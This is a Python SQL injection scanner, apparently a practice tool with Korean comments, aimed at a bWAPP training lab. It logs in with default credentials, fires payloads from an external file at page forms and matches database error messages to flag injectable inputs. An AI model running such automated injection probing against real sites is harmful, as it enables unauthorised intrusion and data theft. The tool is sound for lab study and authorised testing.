import re
import requests
from urllib.parse import urljoin, urlencode
from bs4 import BeautifulSoup
from pprint import pprint
from colorama import init, Fore
import os

# colorama 초기화
init(autoreset=True)

base_url = "https://bwapp.hakhub.net"
target_url = f"{base_url}/sqli_1.php"  # 예: GET 방식
login_url = f"{base_url}/login.php"
payload_file = "sql.txt"

def get_login_session():
    session = requests.Session()
    data = {
        "login": "bee",
        "password": "bug",
        "security_level": "0",
        "form": "submit"
    }
    session.post(login_url, data=data, verify=False)
    return session

def get_forms(session, url):
    page_content = session.get(url, verify=False).content
    soup = BeautifulSoup(page_content, "html.parser")
    return soup.find_all("form")

def get_form_details(form):
    details = {}
    action = form.attrs.get("action")
    method = form.attrs.get("method", "get").lower()
    inputs = []

    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        if input_name:
            inputs.append({"type": input_type, "name": input_name})

    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details

def load_payloads():
    # modules 폴더 기준에서 프로젝트 루트의 payloads/sql.txt 를 읽도록 함
    base_dir = os.path.dirname(__file__)                      # .../modules
    project_root = os.path.abspath(os.path.join(base_dir, ".."))
    payload_file = os.path.join(project_root, "payloads", "sql.txt")

    if not os.path.isfile(payload_file):
        raise FileNotFoundError(f"Payload file not found: {payload_file}\n"
                                "프로젝트 루트의 payloads/sql.txt가 있는지 확인하세요.")
    with open(payload_file, "r", encoding="utf-8") as f:
        payloads = [line.strip() for line in f if line.strip()]
    return payloads

def check_sql(html):
    sql_errors = {
        "MySQL": [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_",
            r"MySQL Query fail.*"
        ],
        "MariaDB": [r"SQL syntax.*MariaDB"],
        "PostgreSQL": [
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_",
            r"Warning.*PostgreSQL"
        ]
    }

    for db_type, errors in sql_errors.items():
        for error in errors:
            if re.search(error, html, re.IGNORECASE):
                return True, db_type
    return False, None

def sql_injection(session, form_details, base_url, value):
    target = urljoin(base_url, form_details["action"])
    inputs = form_details["inputs"]
    data = {}

    for input_field in inputs:
        if input_field["type"] in ["text", "search"]:
            data[input_field["name"]] = value

    try:
        if form_details["method"] == "get":
            full_url = f"{target}?{urlencode(data)}"
            res = session.get(full_url, verify=False)
        else:
            res = session.post(target, data=data, verify=False)

        is_vulnerable, db_type = check_sql(res.text)
        if is_vulnerable:
            print(Fore.RED + "[+] SQL Injection vulnerability detected!")
            print(Fore.BLUE + f"    DB Type: {db_type}")
            print(Fore.BLUE + f"    URL: {target}")
            if form_details["method"] == "post":
                print(Fore.CYAN + "    Payload (POST Body):")
                pprint(data)
            else:
                print(Fore.CYAN + f"    Full URL: {full_url}")
            print("=" * 50)
    except Exception as e:
        print("Error:", e)

if __name__ == "__main__":
    session = get_login_session()
    forms = get_forms(session, target_url)
    payloads = load_payloads()

    for form in forms:
        form_details = get_form_details(form)
        if form_details["inputs"]:
            print(Fore.GREEN + "[*] Form Found:")
            pprint(form_details)
            for payload in payloads:
                sql_injection(session, form_details, base_url, payload)
